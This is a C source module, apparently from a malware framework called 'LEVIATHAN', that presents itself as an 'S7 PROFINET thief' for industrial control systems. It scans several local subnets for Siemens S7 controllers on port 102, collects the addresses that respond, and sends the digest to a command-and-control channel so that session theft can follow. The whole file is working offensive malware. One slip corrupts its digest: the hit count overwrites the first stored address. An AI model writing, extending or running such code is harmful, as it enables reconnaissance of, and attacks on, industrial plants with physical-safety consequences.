/*
 * LEVIATHAN — S7 PROFINET THIEF (Tier 11, OT/ICS)
 * Probes for Siemens S7 / PROFINET discovery beacons (ISO-on-TCP
 * port 102) on local subnets and emits a small "S7 install" digest.
 * The actual session steal is operator-driven from there.
 */

#include "../include/roles.h"

static const char *g_subnets[] = { "192.168.0", "192.168.1", "10.0.0", NULL };

void lv_role_s7_profinet_thief(void) {
    u8 digest[64];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x5337504E;       /* "S7PN" */
    p += 4;

    u32 hits = 0;
    for (u32 s = 0; g_subnets[s] && p + 16 < sizeof(digest); s++) {
        for (u32 h = 1; h < 255 && p + 16 < sizeof(digest); h++) {
            char ipv4[24];
            int w = snprintf(ipv4, sizeof(ipv4), "%s.%u", g_subnets[s], h);
            if (w <= 0) continue;

            SOCKET sock = socket(AF_INET, SOCK_STREAM, 0);
            if (sock == INVALID_SOCKET) continue;

            struct sockaddr_in tgt = { 0 };
            tgt.sin_family = AF_INET;
            tgt.sin_port   = htons(102);     /* ISO-on-TCP (S7 comm) */
            tgt.sin_addr.s_addr = inet_addr(ipv4);
            if (tgt.sin_addr.s_addr == INADDR_NONE) { closesocket(sock); continue; }

            DWORD tmo = 250;
            setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, (char *)&tmo, sizeof(tmo));
            u32 nb = 1;
            ioctlsocket(sock, FIONBIO, &nb);

            connect(sock, (struct sockaddr *)&tgt, sizeof(tgt));
            fd_set wset;
            FD_ZERO(&wset); FD_SET(sock, &wset);
            struct timeval tv = { 0, 250000 };
            int sel = select(0, NULL, &wset, NULL, &tv);
            int ok = 0;
            if (sel > 0) {
                int err = 0, el = sizeof(err);
                getsockopt(sock, SOL_SOCKET, SO_ERROR, (char *)&err, &el);
                ok = (err == 0);
            }
            closesocket(sock);

            if (ok) {
                hits++;
                if (p + 4 < sizeof(digest)) {
                    *(u32 *)(digest + p) = tgt.sin_addr.s_addr;
                    p += 4;
                }
            }
        }
    }

    *(u32 *)(digest + 4) = hits;
    if (p > 8) lv_c2_send(digest, p);
}
